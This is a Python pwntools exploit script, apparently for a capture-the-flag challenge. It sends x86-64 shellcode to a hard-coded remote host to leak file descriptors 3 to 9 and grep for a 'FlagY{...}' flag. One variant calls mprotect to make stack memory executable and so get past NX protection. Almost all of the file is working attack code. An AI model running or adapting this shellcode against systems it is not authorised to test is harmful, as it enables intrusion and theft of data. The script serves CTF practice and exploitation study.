#!/usr/bin/env python3
# auto_try_v2_flagy.py
# Versaga - combined pwn tester updated to detect FlagY{...} format
from pwn import *
import re
import sys
import time

# ====== CONFIG ======
HOST = '34.252.33.37'   # <-- غيّر لو لازم
PORT = 31837            # <-- غيّر لو لازم
FD_RANGE = range(3, 10) # try fds 3..9
RECV_TIMEOUT = 4
# ====================

context.update(arch='amd64', os='linux')
context.log_level = 'info'

# Core shellcode template: read(fd, rsp, 0x200); rax -> bytes_read; write(1, rsp, rax)
core_sc = asm("""
    xor rax, rax
    mov rsi, rsp
    mov rdx, 0x200
    syscall           /* read(fd in rdi, buf=rsp, 0x200)  -> rax=bytes_read */
    mov rdx, rax
    mov rax, 1
    mov rdi, 1
    mov rsi, rsp
    syscall
""")

# mprotect variant: make page containing rsp RWX then read into rsp+0x600 and write it
mprotect_sc = asm("""
    /* align RSP to page */
    mov rax, rsp
    and rax, -4096
    mov rdi, rax
    mov rsi, 0x1000
    mov rdx, 7
    mov rax, 10   /* mprotect */
    syscall

    /* read into higher buffer to avoid smashing code */
    lea rsi, [rsp+0x600]
    mov rdx, 0x300
    xor rax, rax
    syscall        /* read(fd in rdi, buf=rsi, 0x300) -> rax = nread */

    mov rdx, rax
    mov rax, 1
    mov rdi, 1
    lea rsi, [rsp+0x600]
    syscall
""")

# utility: build shellcode that sets rdi to fd and appends chosen core
def build_sc_for_fd(fd, core):
    pre = asm(f"mov rdi, {fd}")
    return pre + core

# === FLAG regex updated to match FlagY{...} exactly ===
# Allow up to 400 chars inside braces; non-greedy would also work but we keep explicit negative-class
flag_re = re.compile(r"(FlagY\{[^\}]{1,400}\})")

def try_variant(core, try_send_len_prefix=True):
    """
    Try a core (either core_sc or mprotect_sc) across fd range.
    Returns (found, details) where found is boolean and details is string output.
    """
    for fd in FD_RANGE:
        sc = build_sc_for_fd(fd, core)
        info(f"[*] Trying fd={fd} | shellcode_len={len(sc)} | send_len_prefix={try_send_len_prefix}")
        try:
            p = remote(HOST, PORT, timeout=6)
        except Exception as e:
            warning(f"Could not connect to {HOST}:{PORT} -> {e}")
            return False, f"connect-error: {e}"

        try:
            # best-effort read of prompt
            try:
                prompt = p.recvuntil(b"Send your shellcode:", timeout=2)
                info(f"Prompt: {prompt!r}")
            except Exception:
                # ignore if no explicit prompt
                pass

            # Attempt 1: send length newline then raw (some services expect this)
            sent = False
            if try_send_len_prefix:
                try:
                    p.sendline(str(len(sc)))
                    p.send(sc)
                    sent = True
                except Exception as e:
                    warning(f"Failed sending with length prefix: {e}; will try raw send fallback")

            # Fallback: send raw bytes only
            if not sent:
                try:
                    p.send(sc)
                except Exception as e:
                    warning(f"Failed raw send: {e}")
                    p.close()
                    continue

            # collect output
            try:
                out = p.recvall(timeout=RECV_TIMEOUT)
            except Exception:
                # try a short sleep and a nonblocking read
                time.sleep(0.5)
                try:
                    out = p.recvall(timeout=1)
                except Exception:
                    out = b''

            if not out:
                info(f"fd={fd}: no output (connection closed or no response).")
                p.close()
                continue

            text = out.decode('latin-1', errors='replace')
            info(f"fd={fd} OUTPUT (len={len(out)}):\n{text}")
            m = flag_re.search(text)
            if m:
                found_flag = m.group(0)
                success(f"=== FLAG FOUND (fd={fd}): {found_flag} ===")
                # print and return full output too
                print(found_flag)
                p.close()
                return True, text
            else:
                # show hex head for debugging if looks binary
                head = out[:256]
                hexhead = head.hex()
                info(f"fd={fd}: no clear flag. head(hex 256): {hexhead[:200]}...")
                p.close()
                continue

        except Exception as e:
            warning(f"Error during exploitation on fd={fd}: {e}")
            try:
                p.close()
            except:
                pass
            continue

    return False, "no-output-from-any-fd"

def main():
    info("Starting auto-try for v2 (strategy order: simple -> length-prefix variations -> mprotect)")
    # 1) Try core normally (with length-prefix enabled)
    ok, details = try_variant(core_sc, try_send_len_prefix=True)
    if ok:
        return

    # 1b) Try core without length-prefix (some services break with line endings)
    ok, details = try_variant(core_sc, try_send_len_prefix=False)
    if ok:
        return

    # 2) Try mprotect variant (in case NX is set)
    info("Trying mprotect variant (makes memory RWX then reads).")
    ok, details = try_variant(mprotect_sc, try_send_len_prefix=True)
    if ok:
        return

    info("Tried all automated variants. No FlagY{...} detected.")
    print("\n=== Diagnostics ===")
    print("Tried fds:", list(FD_RANGE))
    print("Variants tried: core_sc (with/without len-prefix), mprotect_sc (with len-prefix)")
    print("If still no result, recommended next steps:")
    print(" - Run the binary locally, check checksec (NX/PIE) and whether it expects a length first.")
    print(" - Try a tiny debug shellcode that writes 'HELLO' to stdout to confirm code execution.")
    print(" - If NX/PIE active, collect binary (ELF) and we can attempt a ROP chain (needs ELF).")
    print(" - Paste here any output you got (raw or hex) and I will analyze it for the flag.")
    return

if __name__ == '__main__':
    main()
